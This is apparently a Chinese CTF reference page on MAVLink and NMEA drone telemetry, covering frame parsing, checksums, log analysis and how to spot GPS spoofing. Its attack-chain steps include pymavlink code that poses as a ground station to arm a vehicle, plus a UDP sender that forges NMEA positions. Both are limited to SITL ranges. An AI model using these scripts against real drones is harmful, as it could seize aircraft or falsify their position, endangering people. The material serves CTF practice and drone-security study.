---
title: CTF Misc - 无人机遥测与 GPS：MAVLink 与 NMEA
categories: ["misc"]
topics:
  - MAVLink 帧与 CRC
  - 消息 ID 与地面站端口
  - pymavlink 收发与控制
  - NMEA 0183 与校验
  - GPS 欺骗与干扰判定
  - SITL 靶场
signals:
  - mavlink
  - drone
  - uav
  - nmea
  - gps
  - telemetry
  - ardupilot
load_when: 题目给出无人机遥测 pcap/串口日志、MAVLink 帧或 NMEA 语句，需要解析位置数据、注入指令或判定 GPS 欺骗。
---

# CTF Misc - 无人机遥测与 GPS：MAVLink 与 NMEA

> **适用版本**: MAVLink v1/v2（2023 规范），pymavlink 2.4.4x，ArduPilot 4.5，PX4 1.14，MAVProxy 1.8.7x，gpsd 3.25
> **最后更新**: 2026-12-03
> **覆盖**: MAVLink 帧结构与 CRC_EXTRA、常用 msgid 与端口、pymavlink 收发、NMEA 0183 语句与校验、GPS 欺骗/干扰的流量侧判定、SITL 靶场搭建
> **参考**: MAVLink 序列化规范、MAVLink 版本页、Trimble NMEA GGA 文档、gpsd NMEA 说明、Damn Vulnerable Drone

---

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [MAVLink 帧结构与校验](#mavlink-帧结构与校验)
  - [消息 ID 与地面站端口](#消息-id-与地面站端口)
  - [pymavlink 收发与控制](#pymavlink-收发与控制)
  - [NMEA 0183 语句与校验](#nmea-0183-语句与校验)
  - [GPS 欺骗与干扰判定](#gps-欺骗与干扰判定)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

这里的题几乎都是**流量题**：给一段 UDP 抓包（地面站与飞控之间）或串口日志，要么还原飞行轨迹/任务，要么注入指令拿 flag。MAVLink **没有认证**，任何能发包的人都能冒充地面站——这点是绝大多数题的核心。

第一信号：

- pcap 里出现 UDP 14550/14551/14540/5760，或 TCP 5760，或串口 57600/921600。
- 载荷首字节 `0xFD`（v2）或 `0xFE`（v1），且第 8/6 字节能解出 sysid/compid。
- 出现 `.tlog`/`.bin`/`.mavlink`/`.ulg` 日志扩展名（ArduPilot DataFlash、MAVProxy tlog）。
- 文本里有 `$GPGGA`、`$GPRMC`、`$GNGGA`（多星座前缀 G 换 N），或 `NMEA` 字样。
- 题干提到"无人机"、"定点"、"航线"、"返航"、"ARM"、`GLOBAL_POSITION_INT`。
- 出现 MAVProxy / Mission Planner / QGroundControl 字样。

五分钟检查清单：

```bash
capinfos flight.pcap | head -6
tshark -r flight.pcap -Y 'udp' -T fields -e ip.dst -e udp.dstport | sort | uniq -c | sort -rn | head
tshark -r flight.pcap -Y 'mavlink' -c 5               # Wireshark 自带 mavlink 解析器
xxd -l 64 flight.bin                                   # DataFlash 日志头
grep -aoE '\$G[PN]?(GGA|RMC)[^*]*\*[0-9A-F]{2}' mission.log | head
strings -n 6 flight.tlog | head -30
```

| 现象 | 推断 | 下一步 |
|---|---|---|
| UDP 14550 双向流量 | 地面站 ↔ 飞控 | 解 HEARTBEAT 定 sysid，再找 COMMAND_LONG |
| 首字节 0xFD 且长度字段与包长吻合 | MAVLink v2 | 按 msgid 3 字节解 |
| 首字节 0xFE | MAVLink v1 | msgid 1 字节，无扩展字段 |
| 只有 `$GPxxx` 文本 | 纯 NMEA，GPS 层题 | 先验 XOR 校验 |
| 二进制日志有 `0xA3 0x95` 魔数 | ArduPilot DataFlash | 用 pymavlink 的 DFReader |
| 大量重传/重复 seq | 注入或重放痕迹 | 看 seq 跳变与 sysid |

## 核心知识点

### MAVLink 帧结构与校验

v2 帧（最小 12 字节）：

```
magic(0xFD) | len(1) | incompat_flags(1) | compat_flags(1) | seq(1) |
sysid(1) | compid(1) | msgid(3, 小端) | payload(len) | checksum(2) | [signature(13)]
```

v1 帧：`0xFE | len | seq | sysid | compid | msgid(1) | payload | checksum(2)`。

- 校验是 **CRC-16/MCRF4XX**（X.25 初值 0xFFFF），对本帧除 magic 与末尾校验外所有字节计算，**最后再追加一个 `CRC_EXTRA`** 字节参与运算。CRC_EXTRA 由消息定义算出，每个 msgid 不同，所以"会 CRC16 但算不对"几乎都是漏了 CRC_EXTRA。
- 载荷字段**按类型宽度从大到小重排**（64 位在前，数组按元素宽度），线上顺序与 XML 定义顺序不同，手工解帧必须按重排后的偏移。
- v2 会**截掉载荷末尾的零字节**（len 字段表示实际发送长度），⇒ 解析时按"缺省补零"处理；这也是 v1/v2 混用的常见坑。
- incompat_flags bit0 = 带签名，签名区 13 字节（linkid 1 + timestamp 6 + 6 字节签名），但签名默认不启用。

### 消息 ID 与地面站端口

| msgid | 名称 | 用途 |
|---|---|---|
| 0 | HEARTBEAT | 类型/武装状态/系统状态，握手用 |
| 1 | SYS_STATUS | 电池/传感器健康 |
| 11 | SET_MODE | 切飞行模式 |
| 24 | GPS_RAW_INT | fix_type、卫星数、经纬度（1e7）|
| 30 | ATTITUDE | 姿态角 |
| 32 | LOCAL_POSITION_NED | 本地坐标（米）|
| 33 | GLOBAL_POSITION_INT | 经纬度 1e7、高度 mm、速度 cm/s |
| 65 / 66 | RC_CHANNELS / REQUEST_DATA_STREAM | 遥控通道 / 请求数据流 |
| 70 | RC_CHANNELS_OVERRIDE | 直接覆盖遥控输入 |
| 73 / 76 / 77 | MISSION_ITEM_INT / COMMAND_LONG / COMMAND_ACK | 航点与指令 |
| 84 / 86 | SET_POSITION_TARGET_LOCAL_NED / _GLOBAL_INT | Offboard 位置控制 |
| 253 | STATUSTEXT | 文本消息，flag 常藏这里 |

端口：**14550** 是地面站默认接收口（MAVProxy `--out`），**14551** 常作第二出口，**14540** 是 PX4 的 offboard 口，**5760** 是 SITL 的 TCP 口，串口默认 57600（SiK 数传）与 921600（伴飞电脑）。

### pymavlink 收发与控制

```python
from pymavlink import mavutil
m = mavutil.mavlink_connection('udpin:0.0.0.0:14550')   # 或 udpout:/tcp:/dev/ttyUSB0
m.wait_heartbeat(timeout=10)
print(m.target_system, m.target_component)
m.mav.command_long_send(m.target_system, m.target_component, 400, 0, 1, 0, 0, 0, 0, 0, 0)
msg = m.recv_match(type='GLOBAL_POSITION_INT', blocking=True, timeout=5)
print(msg.lat / 1e7, msg.lon / 1e7, msg.alt / 1000)
```

要点：`400` = `MAV_CMD_COMPONENT_ARM_DISARM`（param1=1 解锁、0 上锁）；`176` = SET_MODE；`511` = SET_MESSAGE_INTERVAL 调流率；`22/21` = 起飞/降落。日志离线解析用 `mavutil.mavlink_connection('flight.tlog')`（tlog）或 `DFReader`（DataFlash `.bin`），逐条 `recv_match()` 即可。

### NMEA 0183 语句与校验

一条 GGA：

```
$GPGGA,123519,4807.038,N,01131.000,E,1,08,0.9,545.4,M,46.9,M,,*47
```

字段顺序（0 起）：0 UTC 时间 `hhmmss.ss`；1 纬度 `ddmm.mmmm`；2 N/S；3 经度 `dddmm.mmmm`；4 E/W；5 定位质量（0 无效、1 GPS、2 DGPS、4 RTK Fixed、5 RTK Float、6 估计/INS）；6 卫星数；7 HDOP；8 海拔；9 单位 M；10 大地水准面差距；11 M；12 差分龄期；13 基站 ID。

- 校验：`$` 与 `*` 之间所有字符**按字节 XOR**，取两位大写十六进制。
- 经纬度是 `度分` 混合：`4807.038` = 48°07.038′，换算十进制度 = 48 + 07.038/60。
- RMC 给速度/航向/日期，GSA 给 PDOP/VDOP 与参与定位的卫星，GSV 是卫星可见性列表，VTG 给对地速度。多星座前缀 `$GNGGA`/`$GLGSV` 表示 GPS+GLONASS 混合，解校验逻辑相同。

### GPS 欺骗与干扰判定

GPS 无认证、无加密，**只要比真信号强就能覆盖接收机**，这是欺骗的物理基础。流量侧可判定的信号：

| 证据 | 含义 |
|---|---|
| 位置瞬间跳变数百米以上 | 欺骗注入或轨迹拼接 |
| 卫星数突增且 SNR 全高 | 模拟器一次性给出全套星 |
| HDOP 从 1.x 突然降到 0.5 以下 | 伪造的"完美"星历 |
| fix_type 从 3 直降 0 且无过渡 | 干扰（jamming）先失锁 |
| 时间戳/UTC 与日志时间不符 | 重放旧星历 |
| 速度与位置变化不自洽（瞬移但速度 0） | 注入时只改位置没改速度 |
| 高度 msL 与 ellipsoid 高差不合理 | 手搓 NMEA 常见错误 |

MAVLink 侧更直接：`GLOBAL_POSITION_INT`/`GPS_RAW_INT` 是普通消息，谁先发包、包从哪来都无所谓，注入即可让地面站显示假位置。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/算法层（MAVLink 帧格式与 CRC_EXTRA、NMEA 0183 的语句与校验是否仍成立）｜L2 实现/库层（pymavlink 2.4.4x、ArduPilot 4.5、PX4 1.14、MAVProxy 1.8.7x 的默认行为）｜L3 工具/环境层（Wireshark 的方言配置、gpsd 版本、端口与串口默认值）｜L4 题型/出题层（「解 pcap 还原航线」是否已被「注入 COMMAND_LONG 拿 flag」和 ULog 二进制日志取代）。
- **L1｜MAVLink v2 帧与 CRC_EXTRA**：仍然成立。0xFD 起始、msgid 占 3 字节、校验用 CRC-16/MCRF4XX（X.25 初值 0xFFFF）再追加一字节 CRC_EXTRA，这套算法自 2013 年起没改，2023 年的规范更新也没动帧层；判据是手算结果与 pymavlink 给出的一致，不一致几乎总是漏了 CRC_EXTRA 那一字节。
- **L1｜载荷字段按宽度重排**：仍然成立。序列化时按类型宽度从大到小重排是规范的一部分，线上顺序与 XML 定义顺序不同，任何版本的 pymavlink 都不会替你改；手工解帧仍要按重排后的偏移算，这是 2024 年题里最容易算错的一步。
- **L1｜MAVLink 2 截掉载荷尾部零字节**：条件可用。v2 会把末尾的零字节裁掉、len 表示实际长度，解析时必须按缺省补零；v1 与 v2 混抓的题里「len 小于结构体固定长度」是正常现象而不是坏包，按固定长度硬切会把后面的包全部解错。
- **L1｜MAVLink 2 签名的默认状态**：条件可用。v2 帧留了 13 字节签名区（incompat_flags 的最低位），但 ArduPilot 4.5 与 PX4 1.14 默认不启用 SIGNING，「能发包就能冒充地面站」这条在 2023 年后仍然成立；判据是连上后看参数表里有没有 SIGNING 相关项。
- **L2｜pymavlink 2.4.4x 的收发接口**：条件可用。mavutil.mavlink_connection 与 recv_match 的接口稳定，但 udpout 连接要先 wait_heartbeat 才拿得到 target_system；2023 年后大量 tlog 是 v2 带扩展字段，给 robust_parsing=True 更不容易整包丢弃。
- **L2｜ArduPilot 4.5 的默认流速率**：窗口收窄。4.5（2024）的默认参数里 SRx 流速率偏低，连上后不一定自动收到 GLOBAL_POSITION_INT，要先发 msgid 511 的 SET_MESSAGE_INTERVAL 显式请求；按 3.x 时代「等几秒就有位置包」写的脚本会一直超时，具体值以各机型默认参数为准。
- **L2｜PX4 的 offboard 切换条件**：条件可用。PX4 1.14 之后 offboard 仍要求持续以 2 Hz 以上发 setpoint 才会切入，注入脚本发一帧 setpoint 就等结果会一直停在 position 模式；要先切模式再持续发，2023 年后的题里这是「注入成功但无人机不动」的常见原因。
- **L1｜NMEA 0183 的 GGA/RMC 与 XOR 校验**：仍然成立。$ 到 * 之间逐字节异或取两位大写十六进制、字段顺序与定位质量取值（0/1/2/4/5/6）在 0183 3.x 之后没变，多星座的 $GNGGA 只是 talker id 不同，校验算法完全一样。
- **L3｜gpsd 3.25 与 Wireshark 方言**：条件可用。gpsd 3.25（2023）的 gpsfake 与 gpsmon 仍能回放文本 NMEA；Wireshark 自带的 mavlink 解析器默认只认 common.xml，自定义 msgid 要在首选项里换方言才解得出，2024 年后的题经常用自定义消息绕开现成脚本。
- **L3｜Remote ID 与 ADS-B 新入口**：条件可用。FAA 的 Remote ID 规则 2023-09 生效后，无人机题开始出现 ASTM F3411 的广播帧（Wi-Fi NAN 或蓝牙），这类包不在 14550 端口上，抓包要先看 802.11 与 BLE，而不是只过滤 UDP。
- **验证**：`tshark -r flight.pcap -Y mavlink -c 5` 能解出 HEARTBEAT 就说明帧层与方言都对，再 `python -c "from pymavlink import mavutil;print(mavutil.mavlink.WIRE_PROTOCOL_VERSION)"` 确认走的是 v2；最后手工对一帧算一次 CRC_EXTRA 与工具结果比对，一致才说明本文的解帧路径当前可用。

## 攻击链与解题流程

### Step 1 定位协议与端点

```bash
tshark -r flight.pcap -q -z conv,udp | head -20
tshark -r flight.pcap -Y 'udp.port==14550' -T fields -e frame.number -e data.data | head -5
```

前提：pcap 可读。失败分支：没有 `mavlink` 解析（老版 Wireshark 需自己写 dissector）时用 `-e data.data` 取原始字节手解；端口不是 14550 就按 Step 0 的 uniq 统计找大流量 UDP 对。

### Step 2 解首帧并确认版本

```python
import struct
def peek(b):
    if b[0] == 0xFD:
        ln, seq, sysid, compid = b[1], b[4], b[5], b[6]
        msgid = int.from_bytes(b[7:10], 'little')
        return dict(v=2, len=ln, seq=seq, sys=int(sysid), comp=compid, msgid=msgid)
    if b[0] == 0xFE:
        ln, seq, sysid, compid, msgid = b[1], b[2], b[3], b[4], b[5]
        return dict(v=1, len=ln, seq=seq, sys=int(sysid), comp=compid, msgid=msgid)
```

前提：能取到 UDP 载荷起始。失败分支：载荷不是从 0xFD 开始说明是 MAVLink 2 的签名包或混了别协议，向后扫描 `\xfd` 并验证长度字段。

### Step 3 全量解析并导出遥测

```bash
mavlogdump.py --types GLOBAL_POSITION_INT --format csv flight.tlog > pos.csv
python3 -c "
from pymavlink import mavutil
m = mavutil.mavlink_connection('flight.tlog')
while True:
    msg = m.recv_match(type=['GLOBAL_POSITION_INT','GPS_RAW_INT'])
    if msg is None: break
    print(msg.get_type(), msg.get_srcSystem(), msg.to_dict())
"
```

前提：tlog/MAVLink 裸流可用 pymavlink 的 `mavlink_connection` 打开。失败分支：DataFlash `.bin` 用 `pymavlink.DFReader.DFReader_binary`；日志被截断时 `recv_match` 会抛异常，包 try/except 跳过。

### Step 4 找 flag 与关键指令

```bash
strings -n 5 flight.tlog | grep -iE 'flag|ctf|secret|mission'
mavlogdump.py --types STATUSTEXT flight.tlog | head -20
```

前提：flag 常以 STATUSTEXT 或 MISSION_ITEM 的参数形式出现。失败分支：没有明文就找 COMMAND_LONG 的 param 与航点经纬度，常需要按公式或地图还原。

### Step 5 注入伪装地面站（有实时目标时）

```python
from pymavlink import mavutil
m = mavutil.mavlink_connection('udpout:127.0.0.1:14550', source_system=255)
m.mav.heartbeat_send(mavutil.mavlink.MAV_TYPE_GCS, mavutil.mavlink.MAV_AUTOPILOT_INVALID, 0, 0, 0)
m.mav.command_long_send(1, 1, 400, 0, 1, 0, 0, 0, 0, 0, 0)   # ARM
```

前提：只在授权的 SITL/靶场里做。失败分支：飞控不响应说明 sysid/compid 不对（先 `wait_heartbeat` 拿真值）；被拒（COMMAND_ACK result=4）说明前置条件不满足（未解锁/模式不对，先用 `176` SET_MODE 切 GUIDED/STABILIZE）。

### Step 6 伪造 GPS（NMEA 侧）

```python
import socket
def nmea(body):
    cs = 0
    for c in body: cs ^= ord(c)
    return f"${body}*{cs:02X}\r\n"
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
pkt = nmea("GPGGA,120000.00,4807.038,N,01131.000,E,1,08,0.9,545.4,M,46.9,M,,")
s.sendto(pkt.encode(), ("127.0.0.1", 10110))   # gpsd 默认 2947；串口注入用 socat
```

前提：目标在听 UDP NMEA（gpsd 或 SITL 的 `--out`）。失败分支：接收端只认串口就用 `socat` 建 pty 对；校验错会被丢弃，先用 Step 4 的 `grep` 比对格式。

## 常见变体与绕过

- **MAVLink 签名**：带签名时需 6 字节密钥，题里若给密钥就按 linkid+timestamp+签名复核；不给则签名包不可伪造。
- **多系统混流**：sysid 不同（1 飞控、255 地面站、2 载荷），先按 sysid 分组再解。
- **DataFlash `.bin`**：`0xA3 0x95` 魔数 + 头长，用 DFReader 而非 mavlink_connection。
- **只给 NMEA 文本**：纯校验题，XOR 算对即可，注意 `$` 与 `*` 不参与、两位大写。
- **轨迹可视化**：把经纬度打到地图（folium/kml）能直接看出被篡改的一段。
- **串口参数**：57600 8N1 是 SiK 默认，921600 是伴飞电脑；波特率错会解析出乱码但仍有 0xFD 模式可循。
- **MAVProxy 中继**：`mavproxy.py --master=... --out=udp:...`，题里出现中继说明有两条链路可对比。

## 工具与脚本模板

```bash
# 抓包侧快速过滤
tshark -r flight.pcap -Y 'mavlink' -T fields -e mavlink.msgid | sort | uniq -c
tshark -r flight.pcap -Y 'mavlink.msgid==33' -T fields -e mavlink.lat -e mavlink.lon
```

```python
# 手搓 CRC-16/MCRF4XX + CRC_EXTRA（需实测：EXTRA 值来自 XML 生成，按 msgid 查表）
def crc16(data: bytes, extra: int = 0) -> int:
    crc = 0xFFFF
    for b in data + bytes([extra]):
        tmp = (b ^ crc) & 0xFF
        tmp = (tmp ^ (tmp << 4)) & 0xFF
        crc = ((crc >> 8) ^ (tmp << 8) ^ (tmp << 3) ^ (tmp >> 4)) & 0xFFFF
    return crc
```

```bash
# SITL + MAVProxy 起靶场（ArduPilot 源码目录）
sim_vehicle.py -v ArduCopter --console --map --out=udp:127.0.0.1:14550
```

```bash
# NMEA 校验自检
python3 -c "b='GPGGA,120000.00,4807.038,N,01131.000,E,1,08,0.9,545.4,M,46.9,M,,'; import functools; print(hex(functools.reduce(lambda a,c:a^ord(c), b, 0)))"
```

## 易错点与验证

| 现象 | 原因 | 处理 |
|---|---|---|
| CRC 算不出 | 漏 CRC_EXTRA 或算进 magic | 从 len 字节开始，末尾追加 EXTRA |
| 字段全是 0 / 错位 | v2 载荷零截断 | 缺省补零后再取字段 |
| msgid 解成天文数字 | v1 当 v2 解 | 看首字节 0xFE/0xFD 分流 |
| 经纬度差 10 倍 | 忘记 1e7 缩放 | 除以 1e7 |
| NMEA 校验不通过 | 把 `$`/`*` 算进去，或小写 | 只算中间段，输出大写 |
| 注入后无响应 | sysid/compid 错 | 先 wait_heartbeat 取真值 |
| gpsd 不收伪造包 | 端口/帧格式错 | 用 10110 而非 2947 试 |
| 轨迹画出来是直线 | 日志只含少数消息 | 按 msgid 统计确认采样率 |

如何确认假设：CRC 自校验——对已知能解析的包重算校验并与原包比对，吻合即 CRC_EXTRA 与偏移正确；NMEA 校验——用题面给的原句反算，与 `*47` 一致即公式正确；注入成功——目标随后发回 `COMMAND_ACK` 且 result=0。

## 进阶方向

- MAVLink 2 签名与 timestamp 单调性校验的绕过分析。
- Offboard 控制（SET_POSITION_TARGET_*）与 geofence 逃逸。
- GPS 中继欺骗（replay）与基于星历的时间同步攻击。
- ArduPilot/PX4 参数注入影响飞行包线。
- 用 bladeRF/USRP 做真实 GPS 信号级欺骗（法律边界严格，需授权）。

## 参考来源

- [MAVLink 序列化规范（帧结构、CRC_EXTRA、字段重排）](https://mavlink.io/en/guide/serialization.html) — 访问于 2026-12-03
- [MAVLink 版本页（v1 与 v2 差异、签名、截断）](https://mavlink.io/en/guide/mavlink_version.html) — 访问于 2026-12-03
- [Trimble NMEA 0183 GGA 字段说明](https://receiverhelp.trimble.com/oem-gnss/nmea0183-messages-gga.html) — 访问于 2026-12-03
- [gpsd 的 NMEA 语句说明（NMEA.txt）](https://github.com/rnorris/gpsd/blob/master/www/NMEA.txt) — 访问于 2026-12-03
- [Damn Vulnerable Drone 靶场](https://github.com/nicholasaleks/Damn-Vulnerable-Drone) — 访问于 2026-12-03
- [Damn Vulnerable Drone 系统架构（SITL/MAVLink 拓扑）](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/System-Architecture) — 访问于 2026-12-03
- [MAVProxy 与 pymavlink 仓库](https://github.com/ArduPilot/pymavlink) — 访问于 2026-12-03
